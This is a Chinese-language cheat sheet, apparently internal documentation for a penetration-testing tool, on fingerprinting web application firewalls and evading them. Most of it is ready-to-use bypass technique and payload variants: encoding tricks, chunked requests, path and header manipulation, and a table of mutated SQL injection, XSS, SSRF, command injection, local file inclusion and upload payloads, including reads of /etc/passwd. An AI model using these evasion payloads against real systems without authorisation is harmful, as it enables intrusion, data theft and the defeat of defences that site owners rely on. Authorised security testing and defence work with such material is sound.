# WAF 指纹与 payload 变形

## 1. WAF 指纹
- 响应头：`cf-ray` / `server: cloudflare`（Cloudflare）、`x-sucuri-id`（Sucuri）、`x-akamai-*`（Akamai）、`x-amz-cf-id`（AWS WAF/CloudFront）、`server: openresty` + 403 拦截页（长亭雷池/安全狗/宝塔）。
- 拦截页：403/406/429 返回 HTML 关键字（`Request blocked`、`Access Denied`、`安全狗`、`拦截`、`waf`）。
- 行为指纹：`?id='` vs `?id=1'` 响应长度差异；时间窗：连续请求第 N 个被拦（速率限制）。

## 2. 通用绕过手段
- **大小写**：`SeLeCt`、`UnIoN`。
- **注释**：SQL `/**/`、`/*!50000SELECT*/`、`#`、`-- -`；XSS `<!-- -->`。
- **空白替代**：`%09 %0a %0b %0c %0d %a0`、`/**/`、`+`、`${IFS}`。
- **双写**：`SELSELECTECT`、`<scr<script>ipt>`。
- **编码**：URL 单/双编码（`%2527`、`%252e%252e%252f`）、HTML 实体（`&#x27;`、`&#39;`）、Unicode（`%u003c`）、base64、hex（`0x73656c656374`）、GBK/宽字节（`%bf%27`）。
- **分块传输**：`Transfer-Encoding: chunked` 把 payload 切块发送绕内容检测。
- **内容类型变换**：`application/x-www-form-urlencoded` ↔ `multipart/form-data` ↔ `application/json` ↔ `text/plain`（表单 `enctype=text/plain` 可构造 JSON）。
- **参数污染 HPP**：`?id=1&id=2'`；JSON 重复键；数组 `id[]=`。
- **路径变形**：`/api/./admin`、`//api/admin`、`/api/%2e%2e/admin`、`;` 矩阵参数、`/api/admin/..;/`。
- **请求头注入**：`X-Forwarded-For: 127.0.0.1`、`X-Original-URL`、`X-Rewrite-URL`、`Content-Type: charset=...`。
- **分段发送**：把 payload 分多次 TCP 发送、超时绕过边缘正则。

## 3. 按漏洞的变形表
| 漏洞 | 原 payload | 变形 |
|---|---|---|
| SQLi | `' OR 1=1-- -` | `%27%20OR%20%31=%31--%20-`、`'/**/OR/**/1=1%23`、`' OR 0x31=0x31` |
| XSS | `<script>alert(1)</script>` | `<img src=x onerror=alert(1)>`、`<svg/onload=confirm(1)>`、`&#60;script&#62;` |
| SSRF | `http://127.0.0.1` | `http://2130706433`、`http://[::ffff:127.0.0.1]`、`http://127.1`、`http://0x7f000001` |
| 命令注入 | `;id` | `%3b+id`、`${IFS}id`、`;c'a't /etc/passwd`、`|id` |
| LFI | `../../etc/passwd` | `....//....//etc/passwd`、`..%2f..%2fetc%2fpasswd`、`..%252f` |
| 上传 | `.php` | `.pHp`、`.php5`、`.phtml`、`.php%00.jpg`、`.php.` |

## 4. 测试方法
- 先确定拦截阈值：逐步加特殊字符观察 403；记录拦截前后响应长度差。
- 用 `ffuf -u URL -w payloads.txt -mr "waf|blocked|403" -s` 或本项目 `nv_attack tool=fuzz`；
- 本项目已有 `web_pentest` 编排 + 各专项扫描脚本（sqli/xss/ssrf/xxe/ssti/cmd/lfi 等）。

## 5. 注意
- 不要对生产高并发 burst；单目标限速 ≤5 req/s；
- 每绕过一次都要回归验证漏洞是否仍然成立（不是只有 WAF 不拦）。
